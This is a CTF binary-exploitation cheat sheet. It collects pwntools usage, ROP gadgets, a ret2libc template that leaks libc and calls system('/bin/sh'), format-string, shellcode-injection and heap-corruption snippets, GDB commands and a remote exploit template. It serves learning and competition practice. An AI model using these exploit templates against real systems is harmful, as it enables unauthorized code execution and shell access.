# 🎴 PWN Quick Reference Card

## Tool Commands (One-Liners)

```bash
# Full analysis
python pwn_analyzer.py binary

# Security check only
python pwn_analyzer.py binary -s

# Basic info
python pwn_analyzer.py binary -b

# Find 50 gadgets
python pwn_analyzer.py binary -g 50

# Disassemble 100 instructions
python pwn_analyzer.py binary -d 100

# GOT/PLT + symbols
python pwn_analyzer.py binary --got

# Memory layouts
python pwn_analyzer.py binary --stack --heap

# All sections
python pwn_analyzer.py binary --sections

# Quick difficulty check
python example_exploit.py binary --quick
```

## Pwntools Essentials

```python
from pwn import *

# Load binary
elf = ELF('./binary')
libc = ELF('./libc.so.6')

# Context
context(arch='amd64', os='linux')
context.log_level = 'debug'

# Connect
io = process('./binary')           # Local
io = remote('host', port)           # Remote
io = gdb.debug('./binary', 'b main')  # GDB

# Send/Receive
io.send(data)
io.sendline(data)
io.sendafter(b'prompt:', data)
data = io.recv(100)
data = io.recvuntil(b'marker')
data = io.recvline()

# Pack/Unpack
p64(0xdeadbeef)         # Pack 64-bit
u64(data.ljust(8, b'\x00'))  # Unpack
p32(addr)               # Pack 32-bit
u32(data)               # Unpack

# Shellcode
shellcraft.amd64.linux.sh()
shellcraft.i386.linux.sh()
asm(shellcraft.sh())

# Cyclic pattern
pattern = cyclic(200)
offset = cyclic_find(0x61616161)

# Interactive
io.interactive()
```

## Common Gadgets (x86-64)

```
pop rdi; ret        # 1st arg (rdi)
pop rsi; ret        # 2nd arg (rsi)  
pop rdx; ret        # 3rd arg (rdx)
pop rax; ret        # syscall number
syscall; ret        # make syscall
ret                 # stack alignment
leave; ret          # function epilogue
```

## ret2libc Template

```python
# Stage 1: Leak libc
payload = flat([
    b'A' * offset,
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.symbols['main']
])
io.sendline(payload)
leak = u64(io.recvline()[:6].ljust(8, b'\x00'))

# Stage 2: Calculate addresses
libc.address = leak - libc.symbols['puts']
system = libc.symbols['system']
binsh = next(libc.search(b'/bin/sh'))

# Stage 3: Call system("/bin/sh")
payload = flat([
    b'A' * offset,
    pop_rdi,
    binsh,
    ret,  # alignment
    system
])
io.sendline(payload)
io.interactive()
```

## Format String

```python
# Leak
"%p %p %p %p"           # Leak stack
"%{}$p".format(offset)  # Specific offset

# Write
payload = fmtstr_payload(offset, {addr: value})
```

## Shellcode Injection

```python
shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(offset, b'A')
payload += p64(buffer_address)
```

## GDB Commands

```bash
# Run
r                   # run
r < input.txt       # run with input
r $(python -c 'print "A"*100')

# Breakpoints
b *0x401234         # break at address
b main              # break at function
info breakpoints    # list
delete 1            # delete breakpoint 1

# Execution
c                   # continue
si                  # step instruction
ni                  # next instruction
finish              # finish function

# Examine
x/20gx $rsp         # 20 qwords at rsp
x/20wx $esp         # 20 words at esp
x/s 0x400000        # string at address
disas main          # disassemble

# Info
info registers      # show registers
info proc map       # memory map
vmmap               # (with peda/gef)
checksec            # (with peda/gef)

# Pattern (with peda)
pattern create 200
pattern offset 0x4141
```

## ROPgadget / ropper

```bash
# Find gadgets
ROPgadget --binary binary | grep "pop rdi"
ropper --file binary --search "pop rdi"

# Generate chain
ROPgadget --binary binary --ropchain
ropper --file binary --chain "execve"
```

## Protection Bypass

```
┌─────────┬──────────────────────────────┐
│ NX      │ ROP / ret2libc               │
│ Canary  │ Leak canary / overwrite      │
│ PIE     │ Leak address / partial write │
│ RELRO   │ ret2libc / ROP (no GOT)      │
└─────────┴──────────────────────────────┘
```

## Common Offsets

```python
# Find offset
from pwn import *
pattern = cyclic(500)
# Run in GDB, get crash address
offset = cyclic_find(crash_address)

# Manual
payload = b'A' * offset + p64(target)
```

## Heap (glibc)

```python
# Tcache poisoning
free(chunk_A)
# Overflow to overwrite chunk_A->next = target
malloc()  # returns chunk_A
malloc()  # returns target

# Double free
free(A)
free(B)
free(A)  # A is double-freed
```

## Exploit Strategy

```
1. Analyze: python pwn_analyzer.py binary
2. Find vuln: overflow, format string, heap
3. Check protections: NX, canary, PIE, RELRO
4. Choose method:
   - No NX: shellcode
   - NX: ret2libc/ROP
   - PIE: leak address first
   - Canary: leak canary first
5. Find offset: cyclic pattern
6. Find gadgets: ROPgadget/ropper
7. Build payload
8. Test locally
9. Exploit remote
10. Get flag! 🚩
```

## One-Liners

```bash
# Checksec
checksec binary

# Strings
strings -t x binary | grep "/bin/sh"

# File info
file binary
rabin2 -I binary

# Run with input
(python exploit.py; cat) | ./binary

# Connect with nc
nc host port < <(python exploit.py)

# GDB with args
gdb -q --args ./binary arg1 arg2
```

## Python Exploit Template

```python
#!/usr/bin/env python3
from pwn import *

binary = './challenge'
elf = ELF(binary)
context.binary = elf

def exploit():
    # io = process(binary)
    io = remote('host', 1337)
    
    # Build payload
    payload = b'A' * OFFSET
    payload += p64(TARGET)
    
    # Send
    io.sendline(payload)
    io.interactive()

if __name__ == '__main__':
    exploit()
```

## Syscall Numbers (x86-64)

```
0   read
1   write
2   open
59  execve
```

## Calling Convention (x86-64)

```
RDI = 1st argument
RSI = 2nd argument
RDX = 3rd argument
RCX = 4th argument
R8  = 5th argument
R9  = 6th argument
Stack alignment: 16 bytes (add ret gadget)
```

## Quick Security Check

```python
elf = ELF('./binary')
print(f"NX:     {elf.nx}")
print(f"Canary: {elf.canary}")
print(f"PIE:    {elf.pie}")
print(f"RELRO:  {elf.relro}")
```

---

**Save this for quick reference during CTFs!**

Print it out or keep it in a separate terminal window.

🔥 Happy Pwning! 🔥
